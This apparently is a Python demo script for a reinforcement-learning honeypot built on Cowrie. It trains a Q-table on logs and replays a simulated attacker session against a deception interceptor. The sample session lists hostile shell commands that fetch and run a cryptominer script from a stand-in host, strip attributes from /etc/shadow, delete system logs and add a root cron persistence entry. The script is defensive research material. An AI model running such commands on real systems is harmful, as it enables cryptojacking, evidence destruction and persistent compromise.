#!/usr/bin/env python3
"""
Q-Cowrie: End-to-End Interactive Demonstration Script

Demonstrates:
1. Parsing Cowrie logs & building transition probability matrix.
2. Offline MDP simulation & Q-table convergence.
3. Real-time attack interception with dynamic response modes (ALLOW, BLOCK, DELAY, INSULT).
4. Interactive shell testing mode.
"""

import os
import sys
import time
import argparse
from tabulate import tabulate

from q_cowrie.constants import (
    AttackState,
    AttackAction,
    ResponseMode,
    STATE_METADATA,
    ACTION_METADATA,
)
from q_cowrie.log_parser import CowrieLogParser
from q_cowrie.q_engine import CowrieMDPEnvironment, QLearningEngine
from q_cowrie.q_cowrie_plugin import QCowrieInterceptor


def run_demo(interactive: bool = False):
    print("=" * 75)
    print("      Q-COWRIE: ADAPTIVE REINFORCEMENT LEARNING HONEYPOT DEMO      ")
    print("=" * 75)

    log_path = "data/sample_cowrie.json"
    threat_intel_path = "data/malicious_domains.txt"
    q_table_path = "models/q_table.json"
    matrix_path = "models/transition_matrix.json"

    # Step 1: Parse and train if model doesn't exist
    print("\n[Phase 1] Pre-Deployment: Log Ingestion & Offline MDP Training")
    parser = CowrieLogParser(malicious_domains_file=threat_intel_path)
    records = parser.parse_log_file(log_path)
    print(f"[*] Ingested {len(records)} command events from '{log_path}'")

    trans_matrix = parser.compute_transition_probabilities(records)
    parser.save_transition_matrix(trans_matrix, matrix_path)

    env = CowrieMDPEnvironment(trans_matrix)
    q_engine = QLearningEngine(alpha=0.1, gamma=0.9, epsilon=0.1)
    metrics = q_engine.train_offline(env, episodes=1000, max_steps=100)
    q_engine.save_q_table(q_table_path)

    print(f"[+] Offline training finished: {metrics['episodes']} episodes, Average Reward: {metrics['average_reward_per_episode']:.2f}")
    print(f"[+] Initial Q-Table saved to '{q_table_path}'. Cold-start problem eliminated.\n")

    # Step 2: Initialize Live Honeypot Interceptor
    print("[Phase 2] Live Honeypot Deployment: Command Interception & Dynamic Deception")
    interceptor = QCowrieInterceptor(
        q_table_path=q_table_path,
        malicious_domains_path=threat_intel_path,
        online_learning=True,
        online_alpha=0.01,
        enable_real_delays=False  # Fast emulation for demo
    )

    sample_attack_stream = [
        ("sess_demo_101", "198.51.100.24", "uname -a"),
        ("sess_demo_101", "198.51.100.24", "cat /proc/cpuinfo | grep 'model name'"),
        ("sess_demo_101", "198.51.100.24", "cd /tmp && curl -O http://miner.darknet.org/xmrig_setup.sh"),
        ("sess_demo_101", "198.51.100.24", "chmod +x /tmp/xmrig_setup.sh"),
        ("sess_demo_101", "198.51.100.24", "/tmp/xmrig_setup.sh -o pool.minexmr.com:443 -u 48ed..."),
        ("sess_demo_101", "198.51.100.24", "top"),
        ("sess_demo_101", "198.51.100.24", "chattr -ia /etc/shadow"),
        ("sess_demo_101", "198.51.100.24", "sudo rm -rf /var/log/*"),
        ("sess_demo_101", "198.51.100.24", "echo '@reboot /tmp/xmrig_setup.sh' >> /var/spool/cron/crontabs/root"),
    ]

    print("\n>>> Simulating Adversary Session (Cryptominer / Botnet Infiltration) <<<\n")

    for idx, (sess_id, ip, cmd) in enumerate(sample_attack_stream, 1):
        print("-" * 75)
        print(f"[Step {idx}] Attacker ({ip}) Executes: $ {cmd}")

        mode, stdout, meta = interceptor.intercept_command(sess_id, cmd, src_ip=ip)

        print(f"  ├─ State:         {meta['state']} ({meta['technique_id']}: {meta['technique_name']})")
        print(f"  ├─ Tactical Act:  {meta['action']}")
        print(f"  ├─ Deception:     {meta['mode']}")
        print(f"  ├─ Step Reward:   +{meta['reward']:.1f} (Session Total: +{meta['current_session_reward']:.1f})")
        print(f"  └─ Honeypot Output:")
        if stdout:
            for line in stdout.strip().split("\n"):
                print(f"       | {line}")
        else:
            print("       | (Command completed with return code 0)")

    session_summary = interceptor.end_session("sess_demo_101")
    print("=" * 75)
    print("                        SESSION SUMMARY REPORT                         ")
    print("=" * 75)
    print(f"Session ID:         {session_summary['session_id']}")
    print(f"Attacker IP:        {session_summary['src_ip']}")
    print(f"Total Commands:     {session_summary['total_commands']}")
    print(f"Final State:        {session_summary['final_state']}")
    print(f"Cumulative Reward:  +{session_summary['total_reward']:.1f}")

    if interactive:
        print("\n" + "=" * 75)
        print("          ENTERING INTERACTIVE Q-COWRIE SHELL EMULATION         ")
        print("   (Type commands like 'uname', 'lscpu', 'chmod', 'top', 'curl http://miner.darknet.org/x', 'exit')")
        print("=" * 75)
        interactive_session = "interactive_sess_001"
        while True:
            try:
                cmd_input = input("\nattacker@debian-srv:~$ ").strip()
                if not cmd_input:
                    continue
                if cmd_input in ("exit", "quit"):
                    print("[*] Session terminated.")
                    break
                mode, stdout, meta = interceptor.intercept_command(interactive_session, cmd_input, "127.0.0.1")
                print(f"[{meta['mode']}] [State: {meta['state']} -> {meta['technique_id']}] [Reward: +{meta['reward']:.1f}]")
                if stdout:
                    print(stdout, end="")
            except (KeyboardInterrupt, EOFError):
                print("\n[*] Exiting interactive shell.")
                break


if __name__ == "__main__":
    cli_parser = argparse.ArgumentParser(description="Q-Cowrie Interactive Demo")
    cli_parser.add_argument("--interactive", action="store_true", help="Launch interactive shell mode")
    cli_args = cli_parser.parse_args()
    run_demo(interactive=cli_args.interactive)
